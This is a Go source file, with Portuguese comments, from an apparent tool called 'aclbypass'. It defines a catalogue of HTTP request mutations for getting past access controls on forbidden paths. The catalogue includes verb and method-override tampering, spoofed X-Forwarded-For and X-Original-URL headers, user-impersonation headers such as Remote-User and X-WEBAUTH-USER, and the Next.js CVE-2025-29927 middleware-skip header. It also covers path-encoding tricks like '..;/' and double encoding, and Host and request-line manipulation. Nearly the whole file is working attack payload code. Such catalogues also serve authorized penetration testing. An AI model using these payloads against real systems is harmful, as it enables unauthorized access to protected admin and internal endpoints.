package main

import (
	"strings"

	"aclbypass/rawreq"
)

type Alvo struct {
	Esquema    string
	Autoridade string
	Endereco   string
	Hostname   string
	Caminho    string
	Query      string
	Pai        string
	Folha      string
	BarraFinal bool
}

type Injecao struct {
	User  string
	IP    string
	Host  string
	IPMeu string
	Nonce string
}

const (
	famVerbo    = "verbo"
	famOverride = "override"
	famIP       = "confianca-ip"
	famPath     = "confianca-path"
	famUser     = "confianca-user"
	famCaminho  = "path-cru"
	famLinha    = "linha"
)

func ordemFamilia(f string) int {
	switch f {
	case famCaminho:
		return 0
	case famLinha:
		return 1
	case famVerbo:
		return 2
	case famOverride:
		return 3
	default:
		return 4
	}
}

func eixoDaFamilia(f string) string {
	switch f {
	case famIP, famPath, famUser:
		return "confianca"
	case famCaminho:
		return "path"
	default:
		return f
	}
}

type Mut struct {
	Nome    string
	Familia string
	Nota    string
	Aplicar func(p *rawreq.Pedido, a Alvo, inj Injecao)
}

func Base(a Alvo) rawreq.Pedido {
	return rawreq.Pedido{
		Metodo:  "GET",
		AlvoCru: a.Caminho + a.Query,
		Versao:  rawreq.VersaoPadrao,
		Host:    a.Autoridade,
	}
}

func Montar(a Alvo, inj Injecao, muts ...Mut) rawreq.Pedido {
	p := Base(a)
	ord := append([]Mut{}, muts...)
	for i := 1; i < len(ord); i++ {
		for j := i; j > 0 && ordemFamilia(ord[j].Familia) < ordemFamilia(ord[j-1].Familia); j-- {
			ord[j], ord[j-1] = ord[j-1], ord[j]
		}
	}
	for _, m := range ord {
		m.Aplicar(&p, a, inj)
	}
	return p
}

func porCaminho(p *rawreq.Pedido, a Alvo, novo string) {
	p.AlvoCru = novo + a.Query
}

func porCaminhoSemQuery(p *rawreq.Pedido, novo string) { p.AlvoCru = novo }

func hdr(nome, valor string) func(*rawreq.Pedido, Alvo, Injecao) {
	return func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Add(nome, valor) }
}

func hdrIP(nome string, fmtv func(inj Injecao) string) func(*rawreq.Pedido, Alvo, Injecao) {
	return func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Add(nome, fmtv(inj)) }
}

func caminhoUpper(s string) string { return strings.ToUpper(s) }

func tituloSegmentos(s string) string {
	segs := strings.Split(s, "/")
	for i, x := range segs {
		if x == "" {
			continue
		}
		segs[i] = strings.ToUpper(x[:1]) + x[1:]
	}
	return strings.Join(segs, "/")
}

const hexd = "0123456789abcdef"

func pctByte(c byte) string { return "%" + string(hexd[c>>4]) + string(hexd[c&0xf]) }

func pctTudo(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		b.WriteString(pctByte(s[i]))
	}
	return b.String()
}

func pctPrimeiro(caminho string, duplo bool) string {
	i := strings.IndexFunc(caminho, func(r rune) bool { return r != '/' })
	if i < 0 || i >= len(caminho) {
		return caminho
	}
	cod := pctByte(caminho[i])
	if duplo {
		cod = "%25" + cod[1:]
	}
	return caminho[:i] + cod + caminho[i+1:]
}

func barrasInvertidas(caminho string) string {
	if len(caminho) == 0 {
		return caminho
	}
	return caminho[:1] + strings.ReplaceAll(caminho[1:], "/", `\`)
}

func Catalogo() []Mut {
	var c []Mut
	c = append(c, verbos()...)
	c = append(c, overrides()...)
	c = append(c, confiancaIP()...)
	c = append(c, confiancaPath()...)
	c = append(c, confiancaUser()...)
	c = append(c, caminhos()...)
	c = append(c, linhas()...)
	return c
}

func verbo(nome, metodo, nota string, extra func(p *rawreq.Pedido, a Alvo, inj Injecao)) Mut {
	return Mut{Nome: "verbo:" + nome, Familia: famVerbo, Nota: nota,
		Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
			p.Metodo = metodo
			if extra != nil {
				extra(p, a, inj)
			}
		}}
}

func verbos() []Mut {
	return []Mut{
		verbo("HEAD", "HEAD", "ACL escrita para GET; o handler responde igual a HEAD, sem corpo", nil),
		verbo("OPTIONS", "OPTIONS", "o Allow costuma listar os métodos que o backend aceita naquele caminho", nil),
		verbo("TRACE", "TRACE", "XST: o alvo devolve em message/http o cabeçalho que EU inventei",
			func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Add("X-Aclbypass", inj.Nonce) }),
		verbo("POST", "POST", "`limit_except GET` e `if ($request_method = GET)` só negam GET", nil),
		verbo("PROPFIND", "PROPFIND", "WebDAV vivo no backend: lê o recurso e às vezes lista o diretório",
			func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Add("Depth", "0") }),
		verbo("caixa-baixa", "get", "proxy que casa `GET` literal contra backend que normaliza o método", nil),
		verbo("HCPROBE", "HCPROBE", "verbo inventado: roteador que cai no handler padrão em vez de negar", nil),
	}
}

func overrides() []Mut {
	over := func(nome, cabec string) Mut {
		return Mut{Nome: "hdr:" + cabec, Familia: famOverride,
			Nota: "carrier POST + " + cabec + ": GET — a borda vê POST, a aplicação executa GET",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Metodo = "POST"
				p.Add(cabec, "GET")
			}}
	}
	return []Mut{
		over("X-HTTP-Method-Override", "X-HTTP-Method-Override"),
		over("X-Method-Override", "X-Method-Override"),
		over("X-HTTP-Method", "X-HTTP-Method"),
		over("X-Original-Method", "X-Original-Method"),
		{Nome: "query:_method", Familia: famOverride,
			Nota: "convenção de Rails/Laravel/Symfony na query string",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Metodo = "POST"
				sep := "?"
				if a.Query != "" {
					sep = "&"
				}
				porCaminhoSemQuery(p, a.Caminho+a.Query+sep+"_method=GET")
			}},
		{Nome: "corpo:_method", Familia: famOverride,
			Nota: "a mesma convenção no corpo form-urlencoded",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Metodo = "POST"
				p.Add("Content-Type", "application/x-www-form-urlencoded")
				p.Corpo = []byte("_method=GET")
			}},
	}
}

func confiancaIP() []Mut {
	m := func(nome string, f func(inj Injecao) string, nota string) Mut {
		return Mut{Nome: "hdr:" + nome, Familia: famIP, Nota: nota, Aplicar: hdrIP(nome, f)}
	}
	ip := func(inj Injecao) string { return inj.IP }
	lista := func(inj Injecao) string { return inj.IP + ", " + inj.IPMeu }
	listaInv := func(inj Injecao) string { return inj.IPMeu + ", " + inj.IP }
	v6 := func(Injecao) string { return "::1" }
	lh := func(inj Injecao) string { return inj.Host }
	return []Mut{
		m("X-Forwarded-For", ip, "o clássico: `set_real_ip_from` + `allow 127.0.0.1`"),
		{Nome: "hdr:X-Forwarded-For(::1)", Familia: famIP, Nota: "loopback IPv6: metade dos allowlists só lista o v4",
			Aplicar: hdrIP("X-Forwarded-For", v6)},
		{Nome: "hdr:X-Forwarded-For(host)", Familia: famIP, Nota: "nome em vez de número: parser que resolve o valor",
			Aplicar: hdrIP("X-Forwarded-For", lh)},
		{Nome: "hdr:X-Forwarded-For(lista)", Familia: famIP,
			Nota:    "forma de lista: engana todo parser que pega o PRIMEIRO elemento",
			Aplicar: hdrIP("X-Forwarded-For", lista)},
		{Nome: "hdr:X-Forwarded-For(lista-invertida)", Familia: famIP,
			Nota:    "a mesma lista ao contrário: engana quem pega o ÚLTIMO elemento",
			Aplicar: hdrIP("X-Forwarded-For", listaInv)},
		m("X-Real-IP", ip, "o que o nginx costuma preencher — e que o backend costuma acreditar"),
		{Nome: "hdr:X-Real-IP(::1)", Familia: famIP, Nota: "loopback IPv6", Aplicar: hdrIP("X-Real-IP", v6)},
		m("X-Client-IP", ip, "variante de appliance/Akamai"),
		{Nome: "hdr:X-Client-IP(::1)", Familia: famIP, Nota: "loopback IPv6", Aplicar: hdrIP("X-Client-IP", v6)},
		m("True-Client-IP", ip, "Akamai e Cloudflare Enterprise"),
		m("CF-Connecting-IP", ip, "Cloudflare: acreditado por origem mal configurada"),
		m("X-Originating-IP", ip, "cabeçalho de e-mail que virou cabeçalho de app"),
		{Nome: "hdr:X-Originating-IP([])", Familia: famIP, Nota: "forma entre colchetes, como o Exchange emite",
			Aplicar: hdrIP("X-Originating-IP", func(inj Injecao) string { return "[" + inj.IP + "]" })},
		m("X-Cluster-Client-IP", ip, "balanceador de cluster (Rackspace, Riverbed)"),
		m("X-Remote-Addr", ip, "backend que copia o valor direto para REMOTE_ADDR"),
		m("X-Custom-IP-Authorization", ip, "cabeçalho de autorização por IP feito em casa"),
		{Nome: "hdr:Forwarded", Familia: famIP, Nota: "RFC 7239: for/host/proto de uma vez",
			Aplicar: hdrIP("Forwarded", func(inj Injecao) string {
				return "for=" + inj.IP + ";host=" + inj.Host + ";proto=http"
			})},
		{Nome: "hdr:Forwarded(for)", Familia: famIP, Nota: "RFC 7239 só com o for",
			Aplicar: hdrIP("Forwarded", func(inj Injecao) string { return "for=" + inj.IP })},
		m("X-Forwarded-Host", lh, "a autoridade que a aplicação acredita ter recebido"),
		m("X-Original-Host", lh, "variante de gateway"),
		m("X-Host", lh, "variante curta, comum em CDN caseira"),
	}
}

func confiancaPath() []Mut {
	raiz := func(cabec string) Mut {
		return Mut{Nome: "hdr:" + cabec + "(raiz)", Familia: famPath,
			Nota: "request-line `/` + " + cabec + " com o caminho negado: a borda libera a `/`",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				porCaminhoSemQuery(p, "/")
				p.Add(cabec, a.Caminho+a.Query)
			}}
	}
	mesmo := func(cabec string) Mut {
		return Mut{Nome: "hdr:" + cabec + "(mesmo)", Familia: famPath,
			Nota: cabec + " igual ao caminho: roteador que reescreve depois da ACL",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Add(cabec, a.Caminho+a.Query)
			}}
	}
	return []Mut{
		raiz("X-Original-URL"), mesmo("X-Original-URL"),
		raiz("X-Rewrite-URL"), mesmo("X-Rewrite-URL"),
		raiz("X-Override-URL"), mesmo("X-Override-URL"),
		{Nome: "hdr:X-Forwarded-Prefix", Familia: famPath,
			Nota: "prefixo no cabeçalho e folha na request-line: a borda nunca vê o prefixo negado",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				porCaminhoSemQuery(p, "/"+a.Folha+a.Query)
				pai := a.Pai
				if pai == "" {
					pai = "/"
				}
				p.Add("X-Forwarded-Prefix", pai)
			}},
		{Nome: "hdr:Referer", Familia: famPath,
			Nota: "ACL caseira que libera quem \"veio de dentro\"",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Add("Referer", a.Esquema+"://"+a.Autoridade+a.Caminho)
			}},
		nextMiddleware("middleware", "13.x/14.x"),
		nextMiddleware("src/middleware", "13.x/14.x com src/"),
		nextMiddleware("middleware:middleware:middleware:middleware:middleware", "15.x (profundidade)"),
		nextMiddleware("pages/_middleware", "12.x"),
	}
}

func nextMiddleware(valor, versao string) Mut {
	return Mut{Nome: "hdr:x-middleware-subrequest(" + versao + ")", Familia: famPath,
		Nota: "Next.js CVE-2025-29927: pula o middleware (auth) — " + versao,
		Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
			p.Add("x-middleware-subrequest", valor)
		}}
}

func confiancaUser() []Mut {
	u := func(cabec string, f func(inj Injecao) string, nota string) Mut {
		return Mut{Nome: "hdr:" + cabec, Familia: famUser, Nota: nota, Aplicar: hdrIP(cabec, f)}
	}
	user := func(inj Injecao) string { return inj.User }
	return []Mut{
		u("Remote-User", user, "auth-proxy que injeta a identidade e backend que confia nela"),
		u("X-Remote-User", user, "a mesma coisa com prefixo X-"),
		u("X-Forwarded-User", user, "variante de gateway"),
		u("X-Auth-Request-User", user, "oauth2-proxy: o backend só lê este cabeçalho"),
		u("X-Auth-Request-Email", func(inj Injecao) string { return inj.User + "@" + inj.Host },
			"oauth2-proxy, forma de e-mail"),
		u("X-WEBAUTH-USER", user, "Grafana/Graylog: login por cabeçalho"),
		{Nome: "hdr:X-Forwarded-Groups", Familia: famUser, Nota: "grupo em vez de usuário",
			Aplicar: hdr("X-Forwarded-Groups", "admin")},
	}
}

func caminho(nome, nota string, f func(a Alvo) string) Mut {
	return Mut{Nome: "path:" + nome, Familia: famCaminho, Nota: nota,
		Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) { porCaminho(p, a, f(a)) }}
}

func caminhoQ(nome, nota string, f func(a Alvo) string) Mut {
	return Mut{Nome: "path:" + nome, Familia: famCaminho, Nota: nota,
		Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) { porCaminhoSemQuery(p, f(a)) }}
}

func caminhos() []Mut {
	semBarra := func(a Alvo) string { return strings.TrimSuffix(a.Caminho, "/") }
	pai := func(a Alvo) string {
		if a.Pai == "" {
			return ""
		}
		return a.Pai
	}
	return []Mut{
		caminho("ponto-final", "`/admin/painel/.` — a location exata deixa de casar, o backend resolve",
			func(a Alvo) string { return semBarra(a) + "/." }),
		caminho("ponto-barra-final", "`/./` no fim: o mesmo com a barra de volta",
			func(a Alvo) string { return semBarra(a) + "/./" }),
		caminho("barra-final", "barra no fim (ou a falta dela): `location =` é literal",
			func(a Alvo) string {
				if a.BarraFinal {
					return semBarra(a)
				}
				return a.Caminho + "/"
			}),
		caminho("barra-dupla-final", "duas barras no fim", func(a Alvo) string { return semBarra(a) + "//" }),
		caminho("barra-dupla-inicio", "`//admin/painel` — só sobrevive com `merge_slashes off`",
			func(a Alvo) string { return "/" + a.Caminho }),
		caminho("barra-tripla-inicio", "três barras: alguns proxies colapsam duas e param",
			func(a Alvo) string { return "//" + a.Caminho }),
		caminho("barra-dupla-meio", "`/admin//painel`", func(a Alvo) string { return pai(a) + "//" + a.Folha }),
		caminho("ponto-inicio", "`/./admin/painel`", func(a Alvo) string { return "/." + a.Caminho }),
		caminho("ponto-barra-dupla-inicio", "`/.//admin/painel`",
			func(a Alvo) string { return "/.//" + strings.TrimPrefix(a.Caminho, "/") }),
		caminho("%2e-inicio", "ponto codificado: a borda não decodifica, o backend decodifica",
			func(a Alvo) string { return "/%2e" + a.Caminho }),
		caminho("%2e-final", "ponto codificado no fim", func(a Alvo) string { return semBarra(a) + "/%2e" }),
		caminho("%2e%2e-travessia", "sobe e volta, codificado: `/admin/%2e%2e/admin/painel`",
			func(a Alvo) string { return pai(a) + "/%2e%2e" + a.Caminho }),
		caminho("ponto-virgula-final", "`;` no fim: parâmetro de caminho do Tomcat/Jetty",
			func(a Alvo) string { return semBarra(a) + ";" }),
		caminho("ponto-virgula-dir", "`/admin;/painel`", func(a Alvo) string { return pai(a) + ";/" + a.Folha }),
		caminho("ponto-virgula-inicio", "`/;/admin/painel`", func(a Alvo) string { return "/;" + a.Caminho }),
		caminho("jsessionid", "`;jsessionid=` — parâmetro de caminho legítimo do servlet",
			func(a Alvo) string { return semBarra(a) + ";jsessionid=aclbypass" }),
		caminho("pontos-ponto-virgula", "`/..;/` — o truque de Spring/Tomcat contra o proxy",
			func(a Alvo) string { return semBarra(a) + "/..;/" }),
		caminho("travessia-ponto-virgula", "`/admin/..;/admin/painel`",
			func(a Alvo) string { return pai(a) + "/..;" + a.Caminho }),
		caminho("espaco-codificado", "espaço no fim: alguns servidores fazem trim, a ACL não",
			func(a Alvo) string { return semBarra(a) + "%20" }),
		caminho("tab-codificado", "tab no fim", func(a Alvo) string { return semBarra(a) + "%09" }),
		caminho("nova-linha-codificada", "%0a no fim (codificado: nada de CR/LF cru no fio)",
			func(a Alvo) string { return semBarra(a) + "%0a" }),
		caminho("ponto-literal", "`/admin/painel.` — trailing dot, o clássico do IIS",
			func(a Alvo) string { return semBarra(a) + "." }),
		caminho("nulo", "%00 no fim: parser em C trunca, parser em managed não",
			func(a Alvo) string { return semBarra(a) + "%00" }),
		caminho("til-final", "`~` no fim", func(a Alvo) string { return semBarra(a) + "~" }),
		caminho("asterisco-final", "`*` no fim", func(a Alvo) string { return semBarra(a) + "*" }),
		caminho("aspas-final", "%22 no fim", func(a Alvo) string { return semBarra(a) + "%22" }),
		caminhoQ("fragmento", "`#` na request-line: a borda corta ali, o backend não recebe",
			func(a Alvo) string { return a.Caminho + a.Query + "#" }),
		caminhoQ("query-vazia", "`?` sem valor: `location =` não casa mais",
			func(a Alvo) string { return a.Caminho + "?" }),
		caminhoQ("query-lixo", "query irrelevante", func(a Alvo) string {
			if a.Query != "" {
				return a.Caminho + a.Query + "&aclbypass=1"
			}
			return a.Caminho + "?aclbypass=1"
		}),
		caminho("caixa-alta", "`/ADMIN/PAINEL` — ACL sensível a caixa, roteador não",
			func(a Alvo) string { return caminhoUpper(a.Caminho) }),
		caminho("caixa-titulo", "`/Admin/Painel`", func(a Alvo) string { return tituloSegmentos(a.Caminho) }),
		caminho("folha-caixa-alta", "só a folha em caixa alta",
			func(a Alvo) string { return pai(a) + "/" + caminhoUpper(a.Folha) }),
		caminho("%61-primeiro", "primeiro caractere percent-encodado: `/%61dmin/painel`",
			func(a Alvo) string { return pctPrimeiro(a.Caminho, false) }),
		caminho("dupla-codificacao", "codificado duas vezes: `/%2561dmin/painel`",
			func(a Alvo) string { return pctPrimeiro(a.Caminho, true) }),
		caminho("codificacao-folha", "folha inteira percent-encodada",
			func(a Alvo) string { return pai(a) + "/" + pctTudo(a.Folha) }),
		caminho("%2f-meio", "barra codificada no meio: `/admin%2fpainel`",
			func(a Alvo) string { return pai(a) + "%2f" + a.Folha }),
		caminho("%252f-meio", "barra codificada duas vezes", func(a Alvo) string { return pai(a) + "%252f" + a.Folha }),
		caminho("barra-invertida", `barra invertida: /admin\painel`, func(a Alvo) string { return barrasInvertidas(a.Caminho) }),
		caminho("%5c-meio", "barra invertida codificada", func(a Alvo) string { return pai(a) + "%5c" + a.Folha }),
		caminho("overlong-utf8", "ponto em UTF-8 overlong: `%c0%ae%c0%ae`",
			func(a Alvo) string { return "/%c0%ae%c0%ae" + a.Caminho }),
		caminho("extensao-json", "`.json` no fim: roteador que ignora a extensão",
			func(a Alvo) string { return semBarra(a) + ".json" }),
		caminho("extensao-html", "`.html` no fim", func(a Alvo) string { return semBarra(a) + ".html" }),
	}
}

func linhas() []Mut {
	return []Mut{
		{Nome: "linha:absoluta", Familia: famLinha,
			Nota: "forma absoluta (RFC 7230 §5.3.2): `GET http://host/admin/painel HTTP/1.1`",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.AlvoCru = a.Esquema + "://" + a.Autoridade + p.AlvoCru
			}},
		{Nome: "linha:absoluta-host-divergente", Familia: famLinha,
			Nota: "forma absoluta apontando para localhost: a borda casa a autoridade, o backend casa o Host",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.AlvoCru = "http://" + inj.Host + p.AlvoCru
				p.Host = inj.Host
			}},
		{Nome: "linha:host-divergente", Familia: famLinha,
			Nota:    "Host: localhost — server{} interno sem a ACL do vhost público",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Host = inj.Host }},
		{Nome: "linha:http10-sem-host", Familia: famLinha,
			Nota: "HTTP/1.0 sem Host: cai no default_server, que raramente tem a mesma ACL",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) {
				p.Versao = "HTTP/1.0"
				p.SemHost = true
			}},
		{Nome: "linha:http10", Familia: famLinha, Nota: "HTTP/1.0 com Host",
			Aplicar: func(p *rawreq.Pedido, a Alvo, inj Injecao) { p.Versao = "HTTP/1.0" }},
	}
}
